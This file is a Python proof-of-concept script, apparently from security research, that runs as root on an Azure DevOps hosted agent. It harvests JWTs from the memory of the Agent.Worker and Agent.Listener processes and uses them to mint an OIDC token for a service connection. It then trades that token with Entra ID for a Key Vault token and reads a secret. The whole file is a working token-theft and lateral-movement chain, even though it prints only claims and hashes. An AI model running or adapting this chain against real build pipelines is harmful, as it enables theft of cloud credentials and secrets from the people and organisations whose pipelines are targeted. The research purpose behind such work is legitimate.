#!/usr/bin/env python3
"""R-1-1 arm M: run as root on our own hosted job VM. Collect JWTs from Agent.Worker/Listener memory, keep Azure DevOps
ones, and for each: connectionData identity, then oidctoken for SC_ID. Prints claims + sha256 only, never a token."""
import os, re, json, sys, hashlib, base64, urllib.request, urllib.error, urllib.parse
E = os.environ; MK = E.get('MARK', 'MSOBB-R11'); out = lambda d: print(MK + '|' + json.dumps(d), flush=True)
def pl(t):
    try: p = t.split('.')[1]; p += '=' * (-len(p) % 4); return json.loads(base64.urlsafe_b64decode(p))
    except Exception: return None
def http(m, url, data=None, h=None):
    if data is not None and not isinstance(data, bytes): data = json.dumps(data).encode()
    try:
        r = urllib.request.urlopen(urllib.request.Request(url, data=data, method=m, headers=h or {}), timeout=60); return r.status, dict(r.headers), r.read().decode(errors='replace')
    except urllib.error.HTTPError as e: return e.code, dict(e.headers), e.read().decode(errors='replace')
pids = []
for p in os.listdir('/proc'):
    if p.isdigit():
        try: c = open(f'/proc/{p}/cmdline', 'rb').read().replace(b'\0', b' ').decode(errors='replace')
        except Exception: continue
        if 'Agent.Worker' in c or 'Agent.Listener' in c: pids.append((int(p), c[:80]))
out({'step': 'M0 agent processes', 'pids': pids, 'uid': os.getuid()})
rx = re.compile(rb'eyJ[A-Za-z0-9_-]{10,}\.eyJ[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{20,}')
toks = {}
for pid, _ in pids:
    try:
        mem = open(f'/proc/{pid}/mem', 'rb')
        for line in open(f'/proc/{pid}/maps'):
            a, perm = line.split()[:2]
            if 'r' not in perm: continue
            s, e = (int(x, 16) for x in a.split('-'))
            if e - s > 512 * 1024 * 1024: continue
            try: mem.seek(s); buf = mem.read(e - s)
            except Exception: continue
            for m in rx.finditer(buf): toks.setdefault(m.group().decode(), pid)
    except Exception as ex: out({'step': 'M0 read error', 'pid': pid, 'err': str(ex)[:120]})
cands = []
for t, pid in toks.items():
    c = pl(t)
    if not isinstance(c, dict): continue
    cands.append((t, c, pid))
out({'step': 'M1 JWTs found', 'count': len(cands), 'summary': sorted({(str(c.get('iss')), str(c.get('aud'))[:60]) for _, c, _ in cands})[:12]})
coll = E['COLL'].rstrip('/') + '/'
url = f"{coll}{E['PROJ']}/_apis/distributedtask/hubs/build/plans/{E['PLAN']}/jobs/{E['JOB']}/oidctoken?api-version=7.1-preview.1&serviceConnectionId={E['SC_ID']}"
tried = 0; got = None
for t, c, pid in cands:
  try:
    if c.get('iss') == 'github': continue
    tried += 1
    if tried > 12: break
    h = {'Authorization': 'Bearer ' + t, 'Accept': 'application/json'}
    s1, hd1, tx1 = http('GET', f"{coll}_apis/connectionData", None, h)
    who = None
    try: who = (json.loads(tx1).get('authenticatedUser') or {}).get('providerDisplayName')
    except Exception: pass
    s2, hd2, tx2 = http('POST', url, {}, {**h, 'Content-Type': 'application/json'})
    fed = None
    try: fed = json.loads(tx2).get('oidcToken')
    except Exception: pass
    rec = {'step': 'M2 candidate', 'pid': pid, 'claims': {k: c.get(k) for k in ('iss', 'aud', 'nameid', 'scp', 'exp', 'appid', 'oid', 'tid', 'idtyp', 'upn', 'unique_name', 'app_displayname')}, 'otherClaimKeys': sorted(c.keys()), 'sha256': hashlib.sha256(t.encode()).hexdigest(),
           'connectionData': s1, 'identity': who, 'oidctoken': s2, 'oidcAid': hd2.get('ActivityId'), 'oidcBody': None if fed else tx2[:200].replace('\r', '').replace('\n', ' ')}
    if fed:
        fc = pl(fed); rec['minted'] = {k: fc.get(k) for k in ('iss', 'sub', 'aud', 'exp')}; rec['mintedSha256'] = hashlib.sha256(fed.encode()).hexdigest(); got = fed
    out(rec)
    if got: break
  except Exception as ex:
    import traceback; out({'step': 'M2 error', 'err': traceback.format_exc()[-400:]})
out({'step': 'M3 done', 'tried': tried, 'minted': bool(got)})
if not got: sys.exit(0)
form = urllib.parse.urlencode({'client_id': E['CLIENT_ID'], 'scope': 'https://vault.azure.net/.default', 'grant_type': 'client_credentials',
    'client_assertion_type': 'urn:ietf:params:oauth:client-assertion-type:jwt-bearer', 'client_assertion': got}).encode()
s, hd, tx = http('POST', f"https://login.microsoftonline.com/{E['TENANT_ID']}/oauth2/v2.0/token", form, {'Content-Type': 'application/x-www-form-urlencoded'})
j = json.loads(tx); kt = j.get('access_token'); out({'step': 'M4 Entra exchange', 'status': s, 'requestId': hd.get('x-ms-request-id'), 'error': j.get('error'), 'codes': j.get('error_codes')})
if not kt: sys.exit(0)
s, hd, tx = http('GET', f"{E['KV_URI'].rstrip('/')}/secrets/{E['KV_SECRET']}?api-version=7.4", None, {'Authorization': 'Bearer ' + kt})
v = (json.loads(tx) if s == 200 else {}).get('value') or ''
out({'step': 'M5 Key Vault read', 'status': s, 'requestId': hd.get('x-ms-request-id'), 'date': hd.get('Date'), 'canaryLen': len(v), 'canarySha256': hashlib.sha256(v.encode()).hexdigest() if v else None})
